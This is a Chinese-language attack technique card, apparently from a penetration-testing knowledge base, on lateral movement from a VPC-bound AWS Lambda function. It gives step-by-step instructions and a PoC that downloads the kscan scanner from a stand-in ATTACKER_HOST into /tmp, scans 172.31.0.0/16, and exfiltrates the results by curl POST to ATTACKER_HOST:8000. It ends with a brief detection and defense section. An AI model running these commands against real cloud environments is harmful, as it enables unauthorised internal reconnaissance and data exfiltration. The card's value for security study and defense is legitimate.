---
id: cloud-serverless-lambda-vpc-internal-scan
title: AWS Lambda 绑定 VPC 后内网探测：/tmp 运行 kscan/fscan 扫同 VPC 的 EC2 并外带结果
type: scenario
domain: cloud
path: cloud/serverless
technique: lambda-vpc-internal-network-scan
aliases:
- Lambda VPC 横向
- Lambda 内网扫描
- serverless 横向移动
- /tmp kscan Lambda
- EC2 安全组 限制 Lambda
- VPC 内网探测
tags:
- cloud
- aws
- lambda
- serverless
- vpc
- lateral-movement
- network-scan
- ec2
- egress
cve: []
severity: medium
confidence: medium
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V817
  verified_at: '2026-11-15T14:22:48+08:00'
  notes: 已对照原文与截图核对：Lambda 启用 VPC 子网/安全组(img49/50)、ENI 出口 172.31.66.124(img56)、EC2 安全组仅 22 导致访问失败后放通成功(img50/54/56)、/tmp 为唯一可写（系统目录 Read-only file system，img60）、默认 3 秒超时 Task timed out(img59)、非 root 无 ICMP 故用 kscan、/tmp/kscan --spy 172.31.0.0/16 --scan -t 200 与 curl 外带结果、VPC 取消后失联(img58) 均与原文一致；正文引用约 10 张 myqcloud 外链图（扫描步骤）未落本地，卡片已注明，相应步骤依据正文文字。AWS 托管服务无版本字段。dedup 除自比对均 related/new，dup-scan 无涉及 pair。未复跑
---

## 一句话结论

Lambda 函数若被配置绑定 VPC/子网，运行时会获得 VPC 内的 ENI 与私网 IP，可直接访问同 VPC 的 EC2 私网地址（受安全组约束）；在函数内获得命令执行后，把扫描器下载到唯一可写的 `/tmp`、chmod 后扫描 `172.31.0.0/16` 等网段，再用 curl 把结果外带，即可从 Serverless 环境横向探测企业内网——取消 VPC 配置后该能力立即消失。

## 原理

- Lambda 默认运行在 AWS 托管的网络环境，只能访问公网/NAT，无法直接访问用户 VPC 的私网地址；开启「高级设置 → 启用 VPC」并选择 VPC、子网与安全组后，Lambda 会在所选子网创建 ENI（测试中函数出口 IP 形如 `172.31.66.124`），从而与同 VPC 的 EC2 私网互通。
- 可达性受目标安全组限制：测试中 EC2 安全组最初只放行 22 端口，Lambda 访问 8000 失败；把安全组入站改为全放行后，Lambda 能访问 EC2 上的 HTTP 服务，证明瓶颈在安全组而非路由。
- Lambda 文件系统除 `/tmp` 外只读：直接 `curl -O` 到当前目录报 `Warning: Failed to create the file ...: Read-only file system`，必须 `curl -o /tmp/kscan ...`、`chmod 777 /tmp/kscan` 后执行。
- Lambda 默认超时 3 秒，扫描会被强制中止（`Task timed out after 3.00 seconds`）；需要把函数超时调到分钟级（测试改为 10 分钟）。Lambda 内不是 root，ICMP/原始套接字受限，fscan 的存活探测可能失败，测试改用 kscan 之类不依赖 ICMP 的工具。
- 结果外带：扫描输出写 `/tmp/ok.txt`，再 `curl -X POST -d "`cat /tmp/ok.txt`" ATTACKER:port` 或 DNS 带出；测试环境从 Lambda 反向连接 EC2 的 nc 监听虽能建立连接但会话会自动断开，因此 HTTP 外带更可靠。
- 边界：未绑定 VPC（VPC 设为「无」）时 Lambda 失去 VPC 内访问；函数无命令执行则只能通过代码本身发起请求；目标安全组/网络 ACL 阻断、子网路由隔离时扫描无结果。

## 触发条件

- 已获得 Lambda 内命令执行（如 S3 事件注入）。
- 该函数被配置了 VPC、子网与安全组（常见于需要访问 RDS/ElastiCache 等内网资源的业务函数）。
- Lambda 可出网到攻击者以获取扫描器与外带结果（有 NAT），或可先把工具放在可访问位置。
- 目标 EC2 安全组允许来自 Lambda 安全组/网段的端口，Lambda 超时足以完成扫描。

## 利用步骤

1. 确认 VPC 绑定：在 Lambda 配置页查看 VPC/子网/安全组，或从函数内 `ip addr` / 访问私网地址判断。
2. 准备扫描器：把 kscan/fscan 的 Linux amd64 二进制放到 Lambda 可访问的 HTTP 服务（如已控 EC2），在函数内 `curl -o /tmp/kscan http://<host>/kscan_linux_amd64`（不可写系统目录）。
3. `chmod 777 /tmp/kscan`，把 Lambda 超时调大（如 10 分钟），执行 `/tmp/kscan --spy 172.31.0.0/16 --scan -t 200 > /tmp/ok.txt`。
4. 安全组不通常先放通目标端口（测试初因 EC2 安全组只开 22 而失败）。
5. 外带结果：`curl -X POST -d "`cat /tmp/ok.txt`" ATTACKER:8000`；对照 fscan/kscan 发现的存活主机与端口继续横向。
6. 若需验证隔离边界：把 Lambda VPC 设为「无」再试访问同一私网地址，确认失联。

## PoC

```bash
# Lambda 函数内（已获命令执行）
curl -o /tmp/kscan http://ATTACKER_HOST/kscan_linux_amd64
chmod 777 /tmp/kscan
/tmp/kscan --spy 172.31.0.0/16 --scan -t 200 > /tmp/ok.txt
curl -X POST -d "`cat /tmp/ok.txt`" ATTACKER_HOST:8000
```

```text
# 测试现象
# 下载到系统目录：Warning: Failed to create the file fscan_amd64: Read-only file system
# 默认超时：Task timed out after 3.00 seconds
# 安全组只开 22 时：Lambda 访问 EC2:8000 失败；放通后收到 POST 请求
# VPC 设为「无」后：无法访问 EC2 私网 172.31.92.92
```

文档在 AWS Lambda（Python 3.7）+ VPC 172.31.0.0/16 + Ubuntu 18.04 EC2 环境验证，部分扫描截图来自外链图床未落本地；未在本机复跑。

## 变体与关联

- 结合 [[cloud-serverless-lambda-s3-event-key-command-injection]] 拿到 Lambda 命令执行；结合 [[cloud-cloud-iam-lambda-runtime-temp-credential-ec2-ssm]] 用角色凭证从 API 侧控制 EC2。
- 其他不出网/受限网络下的横向思路：[[pentest-lateral-movement-frp-egress-allowed-port-selection]]（端口选择）、[[pentest-lateral-movement-egress-port-probe-nginx-curl]]（出网端口探测）；本卡是 Lambda/VPC 特有的内网可达性。
- 变体：只读环境可把工具 base64 写入 `/tmp`；无 NAT 的 VPC 无法下载工具但可访问内网目标；安全组放通后可用端口扫描结果挑选可打服务（RDS、Redis、内部 Web）。
- 边界：Lambda 未绑定 VPC、目标安全组/网络 ACL 拒绝、超时过短、无出网通道时失败。

## 检测与防御

- 最小化 Lambda VPC 权限：仅绑定必要子网/安全组，安全组只放行业务端口到业务对端，禁止 0.0.0.0/0 全放行。
- 限制 Lambda 出网（无 NAT 或出站白名单），阻断扫描器下载与结果外带；审计 `/tmp` 可执行文件与异常进程。
- 检测：CloudWatch 日志/行为监控出现 `kscan`/`fscan`/`/tmp` 可执行文件、向 `172.31.0.0/16` 等大网段的连接扫描；VPC Flow Logs 中 Lambda ENI 对多主机多端口的探测流量。
- 响应：隔离并重建该 Lambda，轮换角色凭证，检查同 VPC 主机是否被进一步利用。
